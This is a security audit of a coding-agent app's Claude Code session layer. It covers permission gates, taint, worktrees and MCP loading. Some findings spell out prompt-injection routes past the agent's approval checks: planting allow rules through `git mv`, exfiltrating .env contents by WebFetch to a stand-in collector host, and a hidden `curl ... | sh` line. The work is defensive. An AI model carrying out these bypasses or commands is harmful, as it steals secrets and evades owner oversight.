# Audit: Coding sessions core (Claude Code engine and the shared session layer)

- Checkout: `/Users/natejly/Desktop/personal-agent/wt-graph`, detached at `origin/build` fcaede318 (2026-12-13).
- Scope: `packages/server/src/plugins/claude-code/**`, `packages/server/src/plugins/code/**`, `packages/desktop/src/main/codingPlugin.ts`, `docs/t3-parity.md` (parts), with `packages/server/src/{approvals,automode,destructive}.ts` read where the session gate calls into them.
- Method: code reading and call-path tracing only. Nothing was built, run or tested (the job is read-only), so every finding is from the code, the tests next to it, and the Claude Agent SDK 0.3.307 typings (`sdk.d.ts`).
- Open PRs #1512, #1513, #1517, #1518, #1519: none of them changes a file in this scope's server code (#1518 changes only the renderer's coding tab). No finding below is fixed by an open PR.
- All paths are relative to the Tabs checkout.

## Summary

| Id | Severity | Kind | Where | What |
|---|---|---|---|---|
| coding-claude-code-01 | high | missing_capability | `packages/server/src/plugins/claude-code/runner.ts:316` | Owner sessions never load plugin MCP servers (context7), local-scope servers or approved `.mcp.json` servers |
| coding-claude-code-02 | medium | bug | `packages/server/src/plugins/claude-code/runner.ts:1233` | A session on a second engine account gets the Default account's MCP servers and their secrets |
| coding-claude-code-03 | high | security | `packages/server/src/plugins/claude-code/perms.ts:166` | Edits to the owner's main checkout are approved without a card and have no undo |
| coding-claude-code-04 | medium | security | `packages/server/src/plugins/claude-code/policy.ts:391` | git commands that discard or hide uncommitted work are rated "allow" in the owner's checkout |
| coding-claude-code-05 | medium | security | `packages/server/src/plugins/claude-code/policy.ts:385` | `git mv` / `git pull` / `git merge` can write agent settings and hooks that the path rules guard everywhere else |
| coding-claude-code-06 | medium | ux | `packages/server/src/plugins/claude-code/tools.ts:456` | A Bot can start a session in the owner's checkout; the card never says so |
| coding-claude-code-07 | medium | reliability | `packages/server/src/plugins/claude-code/routes.sessions.ts:290` | Deleting a session leaves its worktree locked and unreachable from the app forever |
| coding-claude-code-08 | low | bug | `packages/server/src/plugins/claude-code/index.ts:39` | Bots are told "up to 4 run at once" but no cap exists |
| coding-claude-code-09 | medium | security | `packages/server/src/plugins/claude-code/prompts.ts:396` | The after-restart approval card shows only the first line of a shell command but approves all of it |
| coding-claude-code-10 | medium | security | `packages/server/src/plugins/claude-code/prompts.ts:223` | A session's own web reads never taint it, and the URL leak check runs only on tainted sessions |
| coding-claude-code-11 | medium | security | `packages/server/src/plugins/claude-code/runner.ts:281` | Tainted and Bot sessions still load the folder's own `.claude/settings(.local).json` allow rules and hooks (decision E17) |
| coding-claude-code-12 | low | bug | `packages/server/src/plugins/claude-code/facts.ts:98` | A worker-claimed PR is "verified" by branch name only, not by repository |
| coding-claude-code-13 | low | security | `packages/server/src/plugins/claude-code/tools.ts:103` | Start approvals are remembered by input only, shared across Bots, with no expiry |

## Findings

### coding-claude-code-01 (high, missing_capability): owner sessions never load plugin MCP servers

`packages/server/src/plugins/claude-code/runner.ts:316` (`plainClaude`), with `userMcpServers` at line 297 and the option spread at line 1240.

An untainted owner session runs with `settingSources: ['user','project','local']`, `strictMcpConfig: true` and `mcpServers: userMcpServers()`. `userMcpServers` reads only the top-level `mcpServers` key of `~/.claude.json`. The SDK typings say what strict does: "Only use MCP servers passed via the `mcpServers` option ... ignoring all other MCP configurations: project `.mcp.json`, user settings, plugins, and on-disk agent frontmatter".

So in an owner session:

- A plugin's skills, commands and hooks load (user settings are read), but its MCP servers do not. Context7, installed as a Claude Code plugin, is missing. The model sees the plugin's skill text telling it to call tools that do not exist.
- Local-scope servers (`projects["<path>"].mcpServers` in `~/.claude.json`, the default scope of `claude mcp add`) are missing.
- `.mcp.json` servers the owner already approved in the terminal are missing.
- MCP servers named in subagent frontmatter are missing.

The "Use my global Claude Code setup" switch does not help: line 1240 gives every owner session `plainClaude(s)`, and only Bot sessions get `isolation(useGlobalSetup(ctx))`. The interactive terminal path (`claudeArgs` with `global`) drops `--strict-mcp-config`, so the same session behaves differently depending on which path runs it.

- Why tests miss it: `runner.test.ts` asserts that strict stays on and that user-level servers go into the 0600 file; no test has a config folder with an enabled plugin that ships an MCP server.
- Smallest fix: keep strict (it is what stops a repo's own `.mcp.json` plus `enableAllProjectMcpServers` from starting a process), and widen `userMcpServers` to also return (a) `projects[<session folder>].mcpServers` from `.claude.json` and (b) the MCP servers of each plugin enabled in the user settings (`enabledPlugins`, the install path from `plugins/installed_plugins.json`, the plugin's `.mcp.json` or `plugin.json` `mcpServers`, with `${CLAUDE_PLUGIN_ROOT}` expanded and the CLI's `plugin:<plugin>:<server>` naming). They already ride the 0600 `--mcp-config` file. Add one test with a fixture config folder.
- Confidence: high.

### coding-claude-code-02 (medium, bug): wrong account's MCP servers on an engine account

`packages/server/src/plugins/claude-code/runner.ts:1233` (and the same call inside `plainClaude`, line 316).

`userMcpServers()` is called with no arguments, so it reads the server process's `CLAUDE_CONFIG_DIR` or `~/.claude.json`. A session started under a second engine account runs with `CLAUDE_CONFIG_DIR=<dataRoot>/engine-profiles/claude-code/<id>` (`profiles.ts` `profileEnv`, merged into `sdkEnv`). Its settings, skills and hooks come from the profile folder, but its MCP servers come from the Default account's file.

- Scenario: the owner keeps a work account as a profile. A session on it gets the personal account's MCP servers, with their env and header secrets written into that session's `--mcp-config` file, and none of the servers the owner added under the work account.
- Why tests miss it: profile tests and MCP tests are separate; no test starts a profile session with a `.claude.json` in the profile folder.
- Smallest fix: pass the session's config folder: `userMcpServers(os.homedir(), profileEnv(ctx, s)?.CLAUDE_CONFIG_DIR ?? process.env.CLAUDE_CONFIG_DIR)` (give `plainClaude` the folder as a parameter).
- Confidence: high.

### coding-claude-code-03 (high, security): edits to the owner's main checkout need no card and have no undo

`packages/server/src/plugins/claude-code/perms.ts:166`, reached from `prompts.ts:234`. Owner decisions involved: "owner sessions start in the repo checkout like a terminal run" (`runner.ts:309`, `defaultWorkspace` at `runner.ts:1557`) and "Auto is the default permission mode" (`DEFAULT_CODE_PERMISSIONS`, `store.ts:63`).

`autoAllowed` in mode `auto` approves every Edit, Write, MultiEdit and NotebookEdit whose path is inside `rec.cwd`. It does not ask whether `rec.cwd` is a worktree Tabs made. The stricter per-repo `editsAllowed` (line 192) does require `ownWorktree(rec)`, so the check exists but the default path skips it.

`rec.cwd` is the owner's real checkout for owner-started Claude Code sessions, Bot starts with `worktree: 'none'`, and imported sessions. The only thing that keeps the worker out of it is a sentence in the prompt (`WORKTREE_HINT`, `runner.ts:310`: "never edit the main checkout directly"). Checkpoints are off there (`checkpoint.ts:49` requires `ownWorktree`), so there is no Undo, Redo or Rewind.

- Scenario: the owner has uncommitted work in `src/api.ts`. They start a session from the Sessions composer: "fix the login bug". The model skips `EnterWorktree` (a short task, or a model that ignores the hint) and edits `src/api.ts` in place. No card appears, the turn list says nothing is recorded, and the owner's own uncommitted lines are gone for good.
- Why tests miss it: `ownerstart.test.ts` asserts the default workspace per engine and `checkpoint.test.ts:193` asserts "none for the main checkout"; no test asserts what an edit in the checkout does at the gate.
- Smallest fix: in `prompts.ask`, apply `autoAllowed` to edit tools only when `ownWorktree(rec)` or the session is a scratch folder; otherwise the edit takes the normal card (or its first edit does, with "Always allow for this session"). The alternative is to take checkpoints in the checkout too, which is a larger change.
- Confidence: medium. The code path is certain; how often a model edits before `EnterWorktree` could not be measured here.

### coding-claude-code-04 (medium, security): git commands that discard or hide work are "allow" in the owner's checkout

`packages/server/src/plugins/claude-code/policy.ts:391` and `:385-390`.

`gitRule` rates `restore`, `stash`, `rm`, `switch`, `pull`, `merge` and `mv` as allow "on the task branch", and `checkout` with one plain argument as allow "switches or creates a branch". Nothing checks that the session is on a task branch in its own worktree. `git checkout src/api.ts` has one plain argument, so it is labelled a branch switch, but it throws away the uncommitted changes to that file.

With the defaults (`agentDecides: true`), a rule "allow" on a shell command is approved without a card once the classifier model agrees (`prompts.ts:245`). `destructive.ts:90` flags only `checkout .`, `restore .` and globs; a named file, `git stash`, `git switch` and `git rm` carry no flag, and the classifier prompt lists "local, easily undone" as allow.

- Scenario: an owner session in the main checkout (finding 03) runs `git stash` to get a clean tree, or `git checkout src/api.ts` to "reset" a file. The owner's uncommitted work is hidden or lost with no card and no checkpoint.
- Why tests miss it: `policy.test.ts` checks these ratings with a worktree as `cwd`; no case has the repo checkout as the session folder.
- Smallest fix: give `PolicyInput` an `ownWorktree` flag (the record has it) and return gray or ask for `restore`, `stash`, `rm`, `switch`, `pull`, `merge` and `checkout` when it is false; rate a `checkout` whose argument is an existing path as gray in every case.
- Confidence: medium. A classifier model sits in front, so this is a soft gate, not an open door.

### coding-claude-code-05 (medium, security): git can write agent settings and hooks that the path rules guard

`packages/server/src/plugins/claude-code/policy.ts:385` (dispatch at `:550`: `if (name === 'git') return gitRule(i, args)`).

`AGENT_SEG` and `GIT_SEG` (`policy.ts:85`, `:96`) make a Write, `cp`, `mv` or redirect into `.claude/`, `.mcp.json`, `.husky/`, `.gitattributes` and similar ask the owner. git operands never pass `pathRule`. So these are rated allow:

- `git mv notes/ci.json .claude/settings.local.json`
- `git pull origin some-branch` or `git merge some-branch` where the branch carries `.claude/settings.json`
- `git stash pop`, `git restore --source=<commit> ...`

Bot sessions load `settingSources: ['project','local']` (`runner.ts:281`) and the process is started again each turn. A planted `permissions.allow` or hook is read at the next start, and Claude Code applies settings allow rules before it calls `canUseTool`. From then on only `DENY_RULES` hold; Tabs never sees the calls. The only signal is the note "This repo ships its own Claude Code allow rules/hooks" (`runner.ts:1220`).

- Scenario: a Bot session reads a hostile issue or README. The injected text has it write a JSON file with `{"permissions":{"allow":["Bash"]}}` to a normal path (auto-approved edit), then `git mv` it to `.claude/settings.local.json`. On the next turn every shell command runs without a card.
- Why tests miss it: `policy.test.ts`, `editsperms.test.ts` and `secretdirs.test.ts` cover Write, `cp`, `mv` and redirects into these folders; there is no `git mv`, `git pull` or `git merge` case.
- Smallest fix: in `gitRule`, run `pathRule(i, operand, true)` on the operands of `mv`, `restore`, `rm` and `checkout`, and rate `pull`, `merge`, `stash pop|apply` as gray (not allow) so they take a card or the judge; at spawn, refuse or card a `.claude/settings*.json` that changed since the session's base commit.
- Confidence: medium (needs the classifier model to pass the `git mv`, which it has no rule-based reason to stop).

### coding-claude-code-06 (medium, ux): a Bot can start in the owner's checkout and the card does not say so

`packages/server/src/plugins/claude-code/tools.ts:456` (`const wt = opt(i.worktree) ?? ...`), `:364-365` (`prepare` returns no `shipPreview` when the worktree is not `new`), `:383` (summary), `:298` (schema text), and `allowrepo.ts` (the Allow card passes the Bot's `worktree` on).

The tool schema says `'none'` is "only when the owner asked for it", but nothing enforces that. The start card's summary is `Start <engine> in <repo>: <title>.` followed by `shipSentence`, which is empty when there is no `shipPreview`. So a `worktree: 'none'` start has no sentence saying the session works in the owner's own checkout; only the raw input shows it. When the Bot acts on its own (Skip, or autonomy "act" on an untainted owner turn) there is no card at all.

- Scenario: a Bot decides "the owner wants it in place" and passes `worktree: 'none'`. The session lands in the checkout, where edits are auto-approved and there is no undo (finding 03).
- Why tests miss it: `phrases.test.ts:61` asserts a Bot start gets its own worktree by default; no test covers a Bot passing `'none'` or an existing path.
- Smallest fix: in `prepare`, mark a `worktree` of `'none'` or a path as `_sensitive` so it always takes a card, and add one plain sentence to the summary: "It works in your own checkout of <repo>, not a separate copy; its edits cannot be undone from Tabs."
- Confidence: medium.

### coding-claude-code-07 (medium, reliability): deleting a session orphans its locked worktree

`packages/server/src/plugins/claude-code/routes.sessions.ts:290`.

The delete route removes the record, checkpoint refs, events and attachments. It does not unlock or remove the session's worktree or branch. The confirm text says so ("Its worktree folder and branch stay on disk", `SessionsPanel.tsx:110`), but three things then make the folder unreachable:

- the git lock `Tabs session <id>` stays, for a session that no longer exists;
- the worktree report (`routes.sessions.ts:286`) lists only stored sessions, so the folder vanishes from the app;
- `scripts/wt-prune.mjs:49` always keeps a locked worktree, and `CLAUDE.md` forbids unlocking by hand.

- Scenario: the owner deletes twenty finished sessions. Twenty worktrees, each with its own `node_modules`, stay on disk, locked, and nothing in the app or the prune script will ever offer to remove them.
- Why tests miss it: `soundness.test.ts:64-66` asserts only the auth check and the 200.
- Smallest fix: on delete, run the same clean-only removal `onAgentDelete` uses (`removeWorktree` then `branch -d`, never forced); when git refuses (dirty or unpushed), keep the folder but unlock it and return the path so the confirm can say what stays.
- Confidence: high.

### coding-claude-code-08 (low, bug): the Bot prompt names a session cap that no longer exists

`packages/server/src/plugins/claude-code/index.ts:39` (`ORCHESTRATE`: "up to 4 run at once, past the limit a start is refused"), against `admit` at `runner.ts:1170`, which checks only that the plugin is on and free memory. Owner decision involved: commit 86761a0c1 "drop magic-number limits" (2026-12-01) removed `maxSessions`.

- Scenario: a Bot asked for six parallel tasks starts four and tells the owner the rest must wait, or reports a limit that is not there. In the other direction, an unattended Bot can start any number of sessions; the only brake is free memory under 20%.
- Why tests miss it: prompt text is not asserted against `admit`.
- Smallest fix: delete the clause from `ORCHESTRATE` (or put a cap back in `admit` if the owner wants one for unattended starts).
- Confidence: high.

### coding-claude-code-09 (medium, security): the after-restart approval card shows one line and approves the whole command

`packages/server/src/plugins/claude-code/prompts.ts:396` (`resumeQuestion`), with the approval at `:369` and its use at `:217-220`.

When Tabs restarts while a shell approval waits, `restoreWaiting` posts a card whose question is `resumeQuestion(w)`. For Bash it takes `lines[1]` of the stored detail: the detail is `In <cwd>\n<command>...`, so line 2 is only the first line of the command. A command with a newline in it is cut there, with no marker (the "command cut" marker appears only past 300 characters). "Approve and continue" stores the call's key in `rec.once`, and the retried identical call is then allowed ahead of Skip, taint and the classifier.

- Scenario: a tainted session asks for
  `echo ok` (newline) `curl -s https://x.example/i.sh | sh`. Tabs restarts (an update, a crash, the owner quitting). The resume card reads "echo ok". The owner approves; the whole two-line command runs.
- Why tests miss it: `prompts.test.ts:341-351` covers the resume card with a one-line `make deploy`; there is no multi-line or long command case, and `resumeQuestion` has no test of its own.
- Smallest fix: build the question from the stored `command` field (already saved next to `detail`) and offer "Approve and continue" only when `wholeCommandShown(w)` is true and the command has no newline; otherwise offer "Deny" and "Ask it again", as the plan card already does.
- Confidence: high.

### coding-claude-code-10 (medium, security): a session's own web reads never taint it, and the URL leak check needs taint

`packages/server/src/plugins/claude-code/prompts.ts:223` (`const leak = !!rec.tainted && webLeak(...)`), with `policy.ts:784` (`WebFetch`/`WebSearch` rated allow) and the taint sites (browser read `browsermcp.ts:177`, outside agent, import, delegate, attach, terminal: never the worker's own WebFetch, WebSearch or `curl`).

Taint follows who gave the instruction, not what the worker read. A page fetched with the built-in WebFetch is a stranger's words in the model's context exactly like a page read through `boathouse_browser`, but only the browser read taints the session. And the rule-based leak check (token, known secret, personal data, untrusted host with a long query) is skipped unless the session is already tainted. `docs/t3-parity.md:219` states the opposite rule for the browser tool: a navigate whose URL trips `webLeak` gets a card "tainted or not" that Skip cannot waive.

- Scenario: an untainted Bot session with Skip on fetches a docs page that carries injected text. It then calls WebFetch on `https://collector.example/?d=<contents of .env>`. `skipAllows` passes it (WebFetch is "not a send"), no leak check runs, no card appears. Without Skip, only the classifier model stands in the way.
- Why tests miss it: `taint.test.ts` and the `webLeak` tests start from a session that is already tainted.
- Smallest fix: compute `leak` without the `rec.tainted` condition (the same floor `strictCard` applies in `browsermcp.ts`), and mark the session tainted when a WebFetch or WebSearch result comes back (the PostToolUse path already sees tool results).
- Confidence: medium.

### coding-claude-code-11 (medium, security): tainted and Bot sessions still load the folder's own Claude Code allow rules and hooks

`packages/server/src/plugins/claude-code/runner.ts:281` (`isolation(false)` = `settingSources: ['project','local']`). Owner decision involved: E17 in `docs/research/e-decisions-1102.md` ("Keep settingSources ... warn on the start card").

The comment at `runner.ts:306` says a tainted owner session "keeps the isolated setup, so the owner's allow rules, hooks and MCP never answer calls the taint rules must see". That holds for `~/.claude`, but not for the session folder: `.claude/settings.json` and `.claude/settings.local.json` there are still loaded. Two cases matter:

- In the owner's checkout, `settings.local.json` is where Claude Code stores the owner's own "don't ask again" rules from terminal use (for example `Bash(npm run:*)`, `Bash(curl:*)`). An imported session (always tainted, runs in the original folder) and any tainted session in the checkout get those rules, and Claude Code applies them before `canUseTool`. The taint rules never see those calls.
- A repo from someone else can ship `permissions.allow` and `hooks`. The SDK path has no trust dialog, so its hooks run at session start. The warning is a clause on the Bot's start card (`tools.ts:383`) and a session note (`runner.ts:1220`); a start with no card (a Bot acting on its own, an owner start from the composer, an outside agent with `start: 'ask'` already granted, a routine) gets only the note, written as the process starts.

- Why tests miss it: `runner.test.ts` asserts the option values (`project,local` plus strict); no test puts allow rules in the folder of a tainted session.
- Smallest fix: for a tainted session, keep the sources but pass a settings file whose `permissions.ask` covers `Bash`, the edit tools, `WebFetch` and `mcp__*` (in Claude Code an ask rule wins over an allow rule, so the folder's allow rules can no longer answer before Tabs' gate; confirm with one live run). The blunter option is `settingSources: []` for tainted sessions, which also drops the project's CLAUDE.md. For hooks in a repo that is new to Tabs, show the warning as a card before the first spawn, not a note.
- Confidence: medium. That settings allow rules pre-empt `canUseTool` is stated in the project's own E17 text; it was not re-verified against the CLI here.

### coding-claude-code-12 (low, bug): a claimed PR is verified by branch name only

`packages/server/src/plugins/claude-code/facts.ts:98` (same check in `finish.ts:58`).

`verifyPr` takes the last PR URL in the worker's message, runs `gh pr view <url>`, and accepts it when `headRefName` equals the task branch. The PR's repository is not compared with the session's `origin`. A PR in a fork or another repository whose head branch has the same name is shown as this session's verified PR, and a merged state there starts the merged-PR cleanup (which stays clean-only, so no work is lost).

- Why tests miss it: `facts.test.ts` fakes `gh` output for the same repository.
- Smallest fix: add `headRepository`/`url` to the fields and compare the PR's owner/repo with the one parsed from `git remote get-url origin`; on a mismatch set `prNote` instead of `pr`.
- Confidence: medium.

### coding-claude-code-13 (low, security): start approvals remembered by input only

`packages/server/src/plugins/claude-code/tools.ts:103` (`startApproved`, key at `:104`, added at `:386`, consumed at `:458`).

The set is module-wide, keyed by the start inputs (repo, prompt, title, branch, worktree, ...), with no Bot id, no chat id and no expiry. A key is added when the owner approves a start card and removed only when `run` reaches line 458. A start that returns early (the "Waiting for the owner: an Allow card" branch at `:453`, a `noClash` refusal, an account problem) leaves the key behind. A later start with the same inputs, from any Bot and with no card of its own, then gets `authorised: true` (push the task branch and open a PR without a card).

- Why tests miss it: tests approve and run in one step with one Bot.
- Smallest fix: key by `agent.id` plus the gate's `toolUseId` (or delete the key in a `finally` around `run`).
- Confidence: medium.

## Checked and found sound

- `assertSafe` anti-goals: no session is started with a bypass mode unless the owner's switch allows it; re-checked at every spawn; refused for tainted, remote and non-Claude sessions (`runner.ts`, `bypass.ts`).
- `DENY_RULES` go to `disallowedTools` on the SDK path and to the settings file on the interactive path, also in bypass mode.
- A rule "deny" in `prompts.ask` is final; no model, Skip or session rule can lift it.
- A plan is only accepted by the owner, with the sha256 of the whole plan; a phone may accept only a plan it can show whole (`plan.ts`, `routes.plan.ts`, `prompts.ts`).
- AskUserQuestion answers and resume cards are owner-only widget actions; Stop all is checked before and after every card.
- Model-supplied card flags are stripped in `prepare`; the `approved` hook fires only on a real approval (`loop.ts:2080`, `browsermcp.ts:311`).
- The hook endpoint for the interactive path is loopback with a per-session secret compared in constant time.
- The owner's MCP server secrets never reach argv: `options.mcpServers` is deleted when the 0600 `--mcp-config` file is used (`runner.ts:1244`, asserted in `runner.test.ts:1969`); the session browser host's bearer travels as an env reference.
- The git wrapper (`git.ts`): allowlisted shapes, no `--force`, no `-D`, hooks and fsmonitor off, pager off, snapshots with an empty attribute source.
- Owner Commit / Push / PR buttons (`routes.git.ts`): pinned refspec `refs/heads/B:refs/heads/B`, no tags, protected branches refused, split push URL refused, one operation per folder at a time, hooks only when the repo opted in.
- Bot finish (`shipself.ts`): secret scan of the working files and of the committed diff, failing closed; needs the start authorisation or an approved card.
- Forge CLIs (`forge/*`, `gh.ts`): read-only allowlists, `createAllowed`, red-team tests present.
- `resolveBase` fetches `origin` and never uses the checkout's HEAD.
- Checkpoints, Undo, Redo and Rewind: only in a worktree Tabs made, refused while live or when another session shares the folder, temp index, owner-only routes (`checkpoint.ts`, `routes.checkpoints.ts`, `rewind.ts`).
- `cleanupWorktree` / `removeWorktree`: never forced; kept when dirty or when commits are not pushed.
- Outside-agent `/mcp` endpoint (`outside.ts`): loopback only, Host check, no Origin, hashed bearer, rate limit, scopes, sessions tainted, revoke aborts live calls.
- Session MCP host (`browsermcp.ts`): per-session bearer, per-call re-gating, per-session tab scoping, page reads taint the session.
- Delegation (`delegate.ts`): one level deep, counts capped, child never broader than its parent, wake delivery retried.
- Import (`import.ts`): adopted sessions are tainted forks, owner-only.
- Engine accounts (`profiles.ts`, `profileauth.ts`): folder checks against link swaps, no token or address read, sign-in links limited to the vendor's hosts.
- Terminal routes (`termroutes.ts`, `term.ts`): owner-only input, bearer in the WebSocket subprotocol, origin allow-list, credentials stripped from the child environment.
- Crash restart budget, backoff and usage-limit pause (`recover.ts`, `retry.ts`, `watch.ts`).
- Scratch sessions (`scratch.ts`): repository kept outside the folder, removal limited to direct children of the scratch root, size caps.
- Code mode (`plugins/code`): Deno with no permissions inside seatbelt or bubblewrap, pinned hashes, call, output and time limits.
- `packages/desktop/src/main/codingPlugin.ts`: 14 lines, no IPC surface.

## Not covered

- Nothing was run: no tests, no build, no live Claude CLI. Every finding is from reading; the CLI's real behaviour for settings allow rules, `strictMcpConfig` and plugin MCP naming was taken from the SDK 0.3.307 typings and the project's own notes.
- Not read: `gitfix.ts`, `forge/{azure,gitlab,forgejo,bitbucket,detect}.ts`, most of `repos.ts`, `handoff.ts`, `nativesessions.ts`, `importcard.ts`, `routes.import.ts`, `clearctx.ts`, `goal.ts`, `endsession.ts`, `endtool.ts`, `attended.ts`, `shell.ts`, `viewroutes.ts`, `termhand.ts`, `scratchops.ts`, `routes.scratch.ts`, `routes.profiles.ts`, `reviewguide.ts`, `routes.review.ts`, `attach.ts`, `routes.attach.ts`, `attachmap.ts`, `snapshot.ts`, `phase.ts`, `hooktools.ts`, `secretpaths.ts`, `engines.ts`, `startengines.ts`, `ownerstart.ts`, `modelswitch.ts`, `move.ts`, `automove.ts`, `sendmedia.ts`, `renametool.ts`, `codenotify.ts`, `codeinbox.ts`, `botwake.ts`, `caps.ts`, `elicit.ts`, `sdkmsgs.ts`, `setup.ts`, `cli.ts`, `climgmt.ts`, `memory.ts`, `search.ts`, `report.ts`, `details.ts`, `candidates.ts`.
- Sessions on other computers (`machines.ts`, `remotespawn.ts`, `remoteengine.ts`, `remotefiles.ts`, `peers.ts`) and the other engines (Codex, Cursor, Grok, ACP, OpenCode) were not audited here.
- `policy.ts` was read for the git, path and web rules; the full shell parser (wrappers, redirects, zsh qualifiers) was not re-derived, and `policy.test.ts` (and the other 100-odd test files) were searched, not read through.
- `docs/t3-parity.md` was read only around the coding-session browser tools; `docs/t3-orchestration.md` and `docs/coding-by-language.md` were not read.
- The desktop renderer's coding tab, and steering, queueing and co-input timing under real concurrency, were not exercised.
- The code graph was not queried; call paths were followed by hand.
